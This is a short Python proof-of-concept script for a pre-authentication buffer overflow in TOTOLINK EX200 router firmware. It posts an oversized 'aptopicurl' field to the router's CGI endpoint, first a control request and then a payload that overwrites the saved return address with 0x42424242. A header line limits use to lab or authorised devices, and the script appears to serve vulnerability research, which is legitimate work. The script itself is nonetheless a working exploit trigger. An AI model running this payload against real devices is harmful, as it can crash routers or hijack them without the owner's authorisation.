#!/usr/bin/env python3
"""TOTOLINK EX200 V5.2.3c.7200 - pre-auth overflow via aptopicurl.

Only use against a lab instance or a device you own / are authorized to test.
"""
import json
import sys
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.0.1"


def post(value):
    body = json.dumps({"topicurl": "setting/setCSTEInfo", "postapIpAddr": "127.0.0.3",
                       "aptopicurl": value}).encode()
    req = urllib.request.Request(BASE + "/cgi-bin/cstecgi.cgi", body,
                                 {"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            print(r.status, r.read(80))
    except Exception as e:
        print("exception:", type(e).__name__)


if __name__ == "__main__":
    post("A" * 64)                 # control
    post("A" * 252 + "BBBB")       # trigger: saved ra = 0x42424242
